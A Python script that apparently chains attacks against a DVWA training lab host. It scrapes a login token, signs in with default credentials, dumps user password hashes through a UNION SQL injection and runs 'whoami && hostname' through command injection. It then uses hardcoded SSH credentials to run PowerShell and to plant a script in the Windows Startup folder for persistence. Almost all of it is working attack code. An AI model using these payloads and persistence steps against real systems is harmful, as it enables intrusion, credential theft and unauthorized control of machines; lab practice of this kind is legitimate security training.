import requests
import paramiko
import re

dvwa = "http://100.116.182.91/dvwa"
session = requests.Session()

def attackchain(): 
    session.cookies.set("security", "low")
    print("Logging in and capturing token")
    login()
    print("Commiting SQLi attack")
    SQLi()
    print("Commiting cmdi attack")
    cmdi()
    print("Commiting pshell attack")
    pshell()
    print("Commiting startup attack")
    startup()
    print("Done")


def login():
    url = f"{dvwa}/login.php"
    
    token = capture(url)
    if not token:
        print("Failed to capture token\n")
        
    payload = {
        "username": "admin",
        "password": "password",
        "Login": "Login",
        "user_token": token
    }
    
    response = session.post(url, data = payload)
    if "Welcome to" in response.text:
        print("Successfully logged into DVWA.\n")
    else:
        print("Login failed\n")

def capture(url):
    try:
        response = session.get(url)
        token = re.search(r"name=['\"]user_token['\"] \s*value=['\"](.*?)['\"]", response.text)
        if token:
            return token.group(1)
    except Exception as e:
        print(f"Token evaded capture because {e}")
    return None

def SQLi():
    url = f"{dvwa}/vulnerabilities/sqli/"

    token = capture(url)
    
    payload = {
        "id": "1 'UNION SELECT user, password FROM users#",
        "Submit": "Submit"
    }
    
    response = session.post(url, params = payload, data = payload)
    results = re.findall(r"<pre[^>]*>(.*?)</pre>", response.text, re.DOTALL)

    for i, result in enumerate(results, 1):
        result = result.replace("<br />", "\n")
        result = re.sub(r"<.*?>", "", result)
        print(result.strip() + "\n")

def cmdi():
    url = f"{dvwa}/vulnerabilities/exec/"
    
    payload = {
        "ip": "127.0.0.1 && whoami && hostname;",
        "Submit": "Submit"
    }
    
    response = session.post(url, data=payload)
    result = re.search(r"<pre>(.*?)</pre>", response.text, re.DOTALL)
    print(result.group(1).strip() + "\n")

def pshell():
    client = paramiko.SSHClient()
    client.set_missing_host_key_policy(paramiko.AutoAddPolicy())
    client.connect(hostname = "100.116.182.91", username = "labadmin", password = "MiniSOC2026!")
    stdin, stdout, stderr = client.exec_command("powershell.exe -Command Get-Process")
    print(stdout.read().decode())
    client.close()

def startup():
    attackPath = "/home/kali/Desktop/hack.sh"
    transport = paramiko.Transport(("100.116.182.91", 22))
    transport.connect(username = "labadmin", password = "MiniSOC2026!")
    with paramiko.SFTPClient.from_transport(transport) as sftp:
        sftp.put(attackPath, "C:/ProgramData/Microsoft/Windows/Start Menu/Programs/Startup/hack.sh")
    transport.close()
    
attackchain()
